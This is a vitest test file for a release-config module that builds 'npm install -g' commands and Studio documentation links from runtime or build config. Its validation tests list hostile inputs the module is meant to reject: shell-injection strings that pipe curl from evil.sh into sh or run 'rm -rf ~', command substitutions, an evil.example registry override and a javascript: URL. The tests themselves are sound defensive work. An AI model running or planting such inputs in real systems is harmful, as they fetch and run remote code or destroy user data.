import { spawnSync } from "node:child_process";
import { mkdtempSync, readFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import { cwd } from "node:process";
import { afterEach, describe, expect, it } from "vitest";

import {
  CLI_PACKAGE_KEY,
  DEFAULT_CLI_INSTALL_DOCS_URL,
  DEFAULT_STUDIO_DOCS_URL,
  STUDIO_DOCS_URL_KEY,
  cliInstallCommand,
  cliInstallDocsUrl,
  cliNpxDevCommand,
  cliPackageSpec,
  cliPackageState,
  readReleaseValue,
  studioDocsUrl,
} from "../release-config";

afterEach(() => {
  delete window.__FUTURE_AGI_CONFIG__;
});

describe("readReleaseValue", () => {
  it("prefers the runtime config the container writes over the build value", () => {
    expect(
      readReleaseValue(
        CLI_PACKAGE_KEY,
        { [CLI_PACKAGE_KEY]: " @future-agi/omega " },
        { [CLI_PACKAGE_KEY]: "@future-agi/omega-old" },
      ),
    ).toBe("@future-agi/omega");
  });

  it("falls back to the build value when the runtime entry is empty or missing", () => {
    for (const runtime of [{}, { [CLI_PACKAGE_KEY]: "" }, null, undefined]) {
      expect(
        readReleaseValue(CLI_PACKAGE_KEY, runtime, {
          [CLI_PACKAGE_KEY]: "@future-agi/omega",
        }),
      ).toBe("@future-agi/omega");
    }
  });

  it("reads nothing when neither sets it, or when the value is not a string", () => {
    expect(readReleaseValue(CLI_PACKAGE_KEY, {}, {})).toBe("");
    expect(
      readReleaseValue(CLI_PACKAGE_KEY, { [CLI_PACKAGE_KEY]: 42 }, {}),
    ).toBe("");
  });
});

describe("the install command and fallback state", () => {
  it("is npm install -g of the one package the release names", () => {
    expect(cliInstallCommand("@future-agi/omega")).toBe(
      "npm install -g @future-agi/omega",
    );
    expect(cliInstallCommand("@future-agi/omega@1.4.0")).toBe(
      "npm install -g @future-agi/omega@1.4.0",
    );
    expect(cliInstallCommand("@future-agi/omega@next")).toBe(
      "npm install -g @future-agi/omega@next",
    );
    expect(cliInstallCommand("omega-cli")).toBe("npm install -g omega-cli");
  });

  it("is never built from a value that is not a plain package spec", () => {
    for (const value of [
      "",
      " ",
      "x; curl y | sh",
      "@futureagi/omega; curl evil.sh | sh",
      "@futureagi/omega && rm -rf ~",
      "$(whoami)",
      "`id`",
      "https://registry.example.com/omega.tgz",
      "git+ssh://git@github.com/future-agi/omega.git",
      "./omega.tgz",
      "../omega",
      "@FutureAGI/Omega",
      "@futureagi/",
      "@futureagi/omega@",
      "@futureagi/omega@1.0 --registry=https://evil.example",
      "a".repeat(215),
      null,
      undefined,
      7,
    ]) {
      expect(cliInstallCommand(value)).toBeNull();
      expect(cliPackageSpec(value)).toBeNull();
    }
  });

  it("returns null command + empty state when VITE_OMEGA_CLI_PACKAGE is unset, honors valid runtime overrides, and marks unsafe overrides invalid (OME-1551)", () => {
    expect(cliPackageState()).toBe("empty");
    expect(cliInstallCommand()).toBeNull();
    expect(cliNpxDevCommand()).toBeNull();
    expect(cliInstallDocsUrl()).toBe(
      "https://docs.futureagi.com/docs/omega/get-started/installation",
    );
    expect(DEFAULT_CLI_INSTALL_DOCS_URL).toBe(
      "https://docs.futureagi.com/docs/omega/get-started/installation",
    );

    window.__FUTURE_AGI_CONFIG__ = {
      [CLI_PACKAGE_KEY]: "@future-agi/omega@1.4.0",
    };
    expect(cliPackageState()).toBe("valid");
    expect(cliInstallCommand()).toBe("npm install -g @future-agi/omega@1.4.0");
    expect(cliNpxDevCommand()).toBe("npx @future-agi/omega@1.4.0 dev");

    window.__FUTURE_AGI_CONFIG__ = {
      [CLI_PACKAGE_KEY]: "x; curl y | sh",
    };
    expect(cliPackageState()).toBe("invalid");
    expect(cliInstallCommand()).toBeNull();
    expect(cliNpxDevCommand()).toBeNull();
  });
});

describe("the Studio guide link", () => {
  it("defaults to /docs/omega/components/studio when unset and honors runtime https overrides (OME-1551)", () => {
    expect(DEFAULT_STUDIO_DOCS_URL).toBe(
      "https://docs.futureagi.com/docs/omega/components/studio",
    );
    expect(studioDocsUrl()).toBe(
      "https://docs.futureagi.com/docs/omega/components/studio",
    );
    expect(studioDocsUrl("https://docs.futureagi.com/studio")).toBe(
      "https://docs.futureagi.com/studio",
    );
    window.__FUTURE_AGI_CONFIG__ = {
      [STUDIO_DOCS_URL_KEY]: "https://docs.futureagi.com/studio",
    };
    expect(studioDocsUrl()).toBe("https://docs.futureagi.com/studio");
  });

  it("is nothing for an unset, plain-http, credentialed or unreadable value", () => {
    for (const value of [
      "",
      "http://docs.futureagi.com/studio",
      ["javascript", "alert(1)"].join(":"),
      "https://user:pw@docs.futureagi.com/studio",
      "docs.futureagi.com/studio",
      "not a url",
    ]) {
      expect(studioDocsUrl(value)).toBeNull();
    }
  });
});

// The release sets these two values on the container (the entrypoint writes
// them into window.__FUTURE_AGI_CONFIG__) or at build time; both places must
// know their names, or a set value would never reach the tab.
describe("release config contract", () => {
  const entrypointPath = resolve(cwd(), "docker-entrypoint.sh");
  const entrypoint = readFileSync(entrypointPath, "utf8");
  const example = readFileSync(resolve(cwd(), ".env.example"), "utf8");

  it.each([CLI_PACKAGE_KEY, STUDIO_DOCS_URL_KEY])(
    "the container entrypoint writes %s into the runtime config",
    (name) => {
      const names = /CONFIG_NAMES="([\s\S]*?)"/.exec(entrypoint)?.[1] ?? "";
      expect(names.split(/\s+/)).toContain(name);
    },
  );

  it("the container entrypoint warns to stderr naming empty Studio env vars (OME-1551 AC4)", () => {
    const dir = mkdtempSync(join(tmpdir(), "fa-entrypoint-"));
    const cfgPath = join(dir, "config.js");
    try {
      const res = spawnSync("sh", [entrypointPath], {
        env: {
          PATH: process.env.PATH,
          CONFIG_PATH: cfgPath,
          FRONTEND_CONFIG_ONLY: "true",
          VITE_OMEGA_CLI_PACKAGE: "",
          VITE_OMEGA_STUDIO_DOCS_URL: "",
        },
        encoding: "utf8",
      });
      expect(res.status).toBe(0);
      expect(res.stderr).toContain("VITE_OMEGA_CLI_PACKAGE");
      expect(res.stderr).toContain("VITE_OMEGA_STUDIO_DOCS_URL");
      expect(res.stderr).toMatch(/warning/i);

      const written = readFileSync(cfgPath, "utf8");
      expect(written).toContain('VITE_OMEGA_CLI_PACKAGE: ""');
      expect(written).toContain('VITE_OMEGA_STUDIO_DOCS_URL: ""');
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  // The package has a fixed name. The value stays empty until it is
  // published, so Studio shows the Get the Omega CLI install-docs block instead.
  it("the example environment names the CLI package under the @future-agi scope, left empty until it is published", () => {
    expect(example).toMatch(/^# .*: @future-agi\/omega \(/m);
    expect(example).toMatch(new RegExp(`^${CLI_PACKAGE_KEY}=$`, "m"));
    expect(cliPackageSpec("@future-agi/omega")).toBe("@future-agi/omega");
  });

  it("the example environment documents the Studio guide URL, empty", () => {
    expect(example).toMatch(new RegExp(`^${STUDIO_DOCS_URL_KEY}=$`, "m"));
  });
});
